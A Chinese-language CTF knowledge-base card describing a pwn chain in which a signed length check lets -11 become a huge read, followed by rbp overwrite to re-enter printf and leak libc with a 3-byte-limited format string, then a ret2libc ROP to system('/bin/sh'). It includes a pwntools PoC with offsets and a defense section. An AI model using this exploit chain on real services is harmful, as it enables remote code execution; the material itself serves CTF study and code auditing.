---
id: ctf-pwn-signed-length-huge-read-rbp-reentry-format-leak-rop
title: 有符号比较放行负数长度放大 read + 受控 rbp 二次进入 printf：3 字节格式串限制下泄露 libc 再 ROP
type: scenario
domain: ctf
path: ctf/pwn
technique: signed-length-unsigned-read-rbp-reentry-format-leak-rop
tags:
- ctf
- pwn
- signedness
- integer-conversion
- format-string
- stack-overflow
- ret2libc
- non-pie
- amd64
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1082
  verified_at: '2026-12-12T17:46:16+08:00'
  notes: 已对照原文与全部21张图核对：图11确认scanf(%d\n,&v5)后if(v5<=5)vuln(v5)有符号比较；图12确认vuln(unsigned int a1)内char buf[4]与read(0,buf,a1)无符号长度放大；图09确认scanf(%3s,format)与printf(format)三次字节限制；图14确认[rbp+format]与printf调用点0x4012BB附近，exp用0x4012CF二次进入printf；图15为shell回显。负长度-11、%9$p、二次溢出ROP与原文exp一致。无比赛名与URL泄漏字段；affected_versions不适用；与既有binary-pwn-stack-0x10-printf-rbp-leak卡(cos 0.9112)及signed-length-unsigned-password卡机制不同判new成立。未验证点：未在本机复跑。
url: /docs/ctf/pwn/ctf-pwn-signed-length-huge-read-rbp-reentry-format-leak-rop/
draft: false
kb_aliases:
- 负数长度放大 read
- 3 字节格式化字符串
- 控制 rbp 二次 printf
- 非 PIE 二次格式化泄露 libc
- 有符号无符号长度不一致
---

## 一句话结论

`scanf("%d\n", &v5); if (v5 <= 5) vuln(v5);` 用有符号比较允许负数进入，而 `vuln(unsigned int a1)` 把同一个值当无符号长度传给 `read(0, buf, a1)`，`-11` 被放大成巨大长度，溢出处仅 4 字节的栈缓冲区；由于格式串循环每次只允许输入 3 字节，先用这次溢出覆盖保存的 rbp 指向栈上可控区域、把返回地址改回 `printf(format)` 调用点，让程序用攻击者放置的 `%9$p` 二次泄露 libc，再第二次溢出布置 ret2libc。

## 原理

- **检查与使用不一致**：main 中 `v5` 是有符号 int，`if (v5 <= 5)` 允许负数；实际读取的 `vuln` 形参是 `unsigned int`，`-11` 转换成 `0xFFFFFFF5` 这类巨大长度，`read(0, buf, a1)` 可以写入远超 `buf[4]` 的数据，直接溢出保存的 rbp 与返回地址。
- **格式串限制**：main 的循环是 `scanf("%3s", format); printf(format);`，每次最多 3 字节，无法直接在格式串里塞入 `%9$p` 加地址/长 payload；但程序非 PIE，`printf(format)` 的调用点（如 `0x4012CF`）固定，`format` 缓冲区位于 `[rbp + format]`。
- **第一次溢出 = 构造第二次 printf**：payload 覆盖 `buf` 后，把保存的 rbp 改成栈上可控地址（原文 `stack_addr + 0x2120 + 0x10`），返回地址改成 `printf(format)` 调用点；并在该栈地址写好 `%9$p`。函数 `leave; ret` 后 rbp 指向攻击者数据，重新执行 `printf(format)`，`%9$p` 从栈上第 9 个参数位置取出 libc 地址并打印。
- **泄露计算**：从 `you type:` 后读取 14 字节十六进制，减 `__libc_start_main` 偏移 `0x29d90` 得到 libc 基址（偏移随目标 libc 变化）。
- **第二次溢出 = ROP**：`b'aaaaa' + p64(0) + p64(ret) + p64(pop rdi) + p64(bin_sh) + p64(system)`；注意 `scanf` 的缓冲区会吞掉一个字符，实际写入长度与对齐需 gdb 确认。
- **为什么成立**：有符号/无符号转换把「长度上限」变成接近无限的 read；非 PIE 提供固定的 `printf(format)` 调用点与 `[rbp+format]` 语义；受控 rbp 使第二次格式串解析指向攻击者数据，从而突破 3 字节输入限制。

## 触发条件

- 程序存在「有符号比较检查长度、读取函数用无符号形参」的转换不一致，负数能通过检查并放大为巨大长度。
- 溢出目标附近有可覆盖的保存 rbp 与返回地址；二进制非 PIE（`printf(format)` 调用点固定），或能通过泄露得到代码地址。
- 程序有 `printf(format)` 且格式串缓冲区可通过 `rbp` 间接定位；存在可用的 libc 泄露偏移与 ROP gadget。
- `scanf` 的空白/缓冲区行为已知（可用 gdb 确认吞字符与对齐）。

## 利用步骤

1. 运行程序，先输入 `num = 1`、格式串 `%p`，从 `you type:` 后读取栈地址（用于定位可控栈区域）。
2. 输入负数长度（如 `-11`）进入 `vuln`；构造第一次溢出：覆盖 `buf`、把 saved rbp 设为 `stack_addr + 偏移`、返回地址设为 `printf(format)` 调用点，并在目标栈地址放置 `%9$p`。
3. 函数返回后二次执行 `printf(format)`，从输出中取 `%9$p` 的十六进制值，减 libc 偏移得到基址。
4. 再次输入负数长度，构造第二次溢出：`buf` 填充 + `p64(0)` + `ret` 对齐 + `pop rdi` + `/bin/sh` + `system`。
5. 函数返回执行 `system("/bin/sh")`；若第一次泄露偏移不对，按 gdb 调整 `%N$p` 的序号与栈地址偏移。

## PoC

```python
# 仅示意；栈偏移、libc 偏移与 gadget 按目标环境调整
io.sendlineafter(' n = ', '1')
io.sendlineafter('something:', '%p')
io.recvuntil('you type: ')
stack_addr = int(io.recv(14), 16)

io.sendlineafter(' n = ', '-11')
elf_printf = 0x4012CF                       # printf(format) 调用点（非 PIE）
pd = b'-1\x0011' + p64(stack_addr + 0x2120 + 0x10) + p64(elf_printf) + b'%9$p\x00'
io.sendline(pd)

io.recvuntil('type something:')
libc_base = int(io.recv(14), 16) - 0x29d90
pd2 = b'aaaaa' + p64(0) + p64(libc_base + 0x29139) + p64(libc_base + 0x2a3e5)
pd2 += p64(libc_base + next(libc.search(b'/bin/sh\x00'))) + p64(libc_base + libc.symbols['system'])
io.sendline(pd2)
io.interactive()
```

说明：`0x4012CF`、`0x29d90`、`0x29139`、`0x2a3e5` 均为该题环境值；`%9$p` 的序号需按 gdb 中第二次 printf 的栈布局确认。

## 变体与关联

- 变体：负数长度可换成其他「有符号检查 + 无符号使用」的转换（如 `int` 转 `size_t`、`int` 传 `unsigned __int64`），只要最终 read/memcpy 使用放大后的长度即可。
- 变体：若格式串限制更宽，可直接用 `%p` 多次泄露；本链的核心是「用溢出控制 rbp 后二次进入同一 printf」绕过输入长度限制。
- 关联：有符号长度检查 + 无符号形参放大的另一条链（逐字节读、覆盖相邻密码字段）见 [[ctf-pwn-signed-length-unsigned-param-amplify-password-blank-ret2libc]]；off-by-null 栈迁移 + 格式串泄露见 [[ctf-pwn-offbynull-stack-migration-format-leak-ret2libc]]；格式化字符串通用利用见 [[ctf-pwn-format-string-stack-secret-self-compare-auth-ret2libc]]。
- 边界：二进制开启 PIE 且无法泄露代码地址、`printf(format)` 调用点被优化掉、或 `scanf` 行为导致写入偏移不可控时，需要改走其他泄露/ROP 路径。

## 检测与防御

- 代码审计：检查「有符号长度检查 + 无符号形参/长度转换」的不一致，尤其是 `if (len <= N)` 后把 `len` 传给 `read`/`memcpy` 的代码；负数应显式拒绝。
- 格式串：禁止 `printf(user_input)`，格式串必须是常量；`scanf("%3s")` 不能替代输入校验。
- 编译加固：开启 PIE/ASLR、canary、FORTIFY；用 `-Wformat-security` 与静态分析发现用户可控格式串。
- 运行时：监控带 `%p`/`%n` 等格式符的异常输入与由此产生的栈地址泄露；对负数长度参数做边界断言。
